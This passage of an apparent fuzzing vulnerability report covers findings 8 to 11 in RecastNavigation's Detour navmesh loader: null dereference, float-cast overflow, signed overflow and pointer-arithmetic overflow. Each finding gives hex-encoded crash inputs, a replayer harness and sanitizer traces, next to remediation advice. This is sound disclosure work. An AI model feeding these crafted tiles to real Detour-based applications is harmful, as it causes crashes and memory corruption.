  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca7.bin

```

---

## Finding 8: dtPoly::getType() null member access: invalid header leaves poly pointer null

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Include/DetourNavMesh.h:187 in dtPoly::getType`

**Root cause.** The polys pointer produced by addTile is null or OOB due to crafted header fields; getPolyHeight then calls poly->getType() (DetourNavMesh.h:187, reads the areaAndtype member) on a null dtPoly*, dereferencing 0x0+offset (UBSAN: member call on null pointer; ASAN: SEGV near 0x29f).

**Impact.** Null member access causes SEGV (process crash / DoS). Reliably triggered by crafted header fields.

**Remediation.** Add null checks for the poly pointer before getPolyHeight/closestPointOnPoly; during parsing ensure the polys pointer is non-null and polyCount matches the actual allocation.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000017,sig:04,src:000052,time:500,execs:2451,op:quick,pos:208`
- Exit code: `1`

```
AddressSanitizer:DEADLYSIGNAL
=================================================================
==3112182==ERROR: AddressSanitizer: SEGV on unknown address 0x00000000029f (pc 0x55c49b2fe61d bp 0x7ffc00a12f90 sp 0x7ffc00a12f70 T0)
==3112182==The signal is caused by a READ memory access.
==3112182==Hint: address points to the zero page.
    #0 0x55c49b2fe61d in dtPoly::getType() const /work:187:48
    #1 0x55c49b2f229d in dtNavMesh::getPolyHeight(dtMeshTile const*, dtPoly const*, float const*, float*) const /work:687:12
    #2 0x55c49b2f3d06 in dtNavMesh::closestPointOnPoly(unsigned int, float const*, float*, bool*) const /work:741:6

SUMMARY: AddressSanitizer: SEGV /work:187:48 in dtPoly::getType() const
(UBSAN variant: runtime error: member call on null pointer of type 'dtPoly')
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca8.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff0000000000000000000000000100030000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff540000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca8.bin

```

---

## Finding 9: float→unsigned short quantization cast overflow (float-cast-overflow): attacker-controlled geometry makes qfac*minx out of range

- **Severity**: medium
- **CWE**: CWE-681
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:835-840`

**Root cause.** queryPolygons performs (unsigned short)(qfac * minx) while computing quantized bounds. qfac and minx derive from attacker-controlled header fields (bvQuantFactor/bmin/bmax); when the product exceeds the representable range of unsigned short (e.g. -1.16057e+28), the float→unsigned short conversion is undefined behavior (UBSAN float-cast-overflow).

**Impact.** Undefined behavior is itself the flaw: it aborts deterministically under UBSAN/-fno-sanitize-recover builds (SIGILL here); on normal production builds the conversion result is indeterminate, producing wrong quantized bounds that can lead to later OOB indexing or wrong geometry decisions — a data-integrity risk.

**Remediation.** Clamp the float value to [0, 65535] before converting (or use a saturating conversion that checks the range), or rewrite the quantization to clamp before integer math, eliminating float-cast-overflow.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000010,sig:04,src:000052,time:447,execs:2330,op:quick,pos:87`
- Exit code: `1`

```
/work:838:29: runtime error: -1.16057e+28 is outside the range of representable values of type 'unsigned short'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:838:29 in
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_ub1.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0ec0000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff0000000000000000000000000100030000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_ub1.bin

```

---

## Finding 10: Signed integer overflow (links index & neighbour-tile coords): maxLinkCount-1 underflows when maxLinkCount=0x80000000

- **Severity**: medium
- **CWE**: CWE-190
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:1010/1090/1092`

**Root cause.** addTile computes header->maxLinkCount-1 with int (lines 1010/1011); when maxLinkCount=0x80000000 (INT_MIN) this performs -2147483648-1, a signed overflow. A second site is the neighbour-tile coordinate switch(side) (lines 1090/1092, nx--/ny--) which underflows when the coordinate is INT_MIN. Both are driven by attacker-controlled header fields (maxLinkCount, x/y/layer coordinates).

**Impact.** Signed overflow is undefined behavior: stable abort where UBSAN traps; on production builds it corrupts index/size math (the 1010 overflow is exactly the precondition of the links[maxLinkCount-1] OOB write), a data-integrity / memory-corruption risk.

**Remediation.** Use unsigned arithmetic for maxLinkCount-1 and validate the maxLinkCount range during parsing; sanity-check header coordinate fields (x/y/layer) to avoid the INT_MIN neighbourhood.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000069,sig:04,src:000069,time:20347,execs:16903,op:havoc,rep:3`
- Exit code: `1`

```
/work:1090:13: runtime error: signed integer overflow: -2147483648 - 1 cannot be represented in type 'int'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:1090:13 in
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_ub2.bin','wb').write(bytes.fromhex('56414e440700000000000080000000000000020000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6663663f0000000000000000000000000000f0410000f0410000f0410000a040000000000000000000feff000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7d7dffff7d7d7d7d00000000000000000001000000010200000000000000ffffffffffff00000000000000000000000000000000ffffffffcdcccc3d00000000cdcccc3dcdcdcdcc4c3e00000000cecc4c3e0000803f0000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_ub2.bin

```

---

## Finding 11: dtGetThenAdvanceBufferPointer pointer-arithmetic overflow: unchecked buffer += distanceToAdvance with no dataSize guard

- **Severity**: medium
- **CWE**: CWE-466
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `Detour/Include/DetourCommon.h:519`

**Root cause.** addTile advances section pointers via dtGetThenAdvanceBufferPointer: buffer += distanceToAdvance, where distanceToAdvance is computed from attacker-controlled header count fields and never compared against dataSize. When the accumulation exceeds the addressable range the pointer arithmetic overflows (UBSAN: addition of unsigned offset overflowed), producing dangling/OOB pointers that precondition the later OOB read/write.

**Impact.** Undefined behavior is itself the flaw: stable abort under UBSAN builds; on production builds it produces OOB/dangling pointers, the direct precondition of the RC-A2/RC-A3 OOB accesses — the root of the memory-corruption chain.

**Remediation.** At every dtGetThenAdvanceBufferPointer call site validate distanceToAdvance <= remaining bytes; or introduce a bounds-aware reader carrying a remaining-size state into addTile that rejects advances past the end of data.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000023,sig:04,src:000052,time:526,execs:2507,op:havoc,rep:16`
- Exit code: `1`

```
/work:519:9: runtime error: addition of unsigned offset to 0x612000000284 overflowed to 0x611ffc7c02a8
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:519:9 in
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_ub3.bin','wb').write(bytes.fromhex('56414e4407000000000000000000000000000000000000df000000000300000001000000010000000000000001000000020000000100e7ff00000000000000409a99193f6666663fe5fb000000000000000000000000f0410000f041000000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff0000000000000000000000000000000000000000ffff0000000000001f000000000000007f010003000000000000000000000000000000810000000000000100000003000000000200000000ff006f00000000010000000000000000ff07ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_ub3.bin

```

---
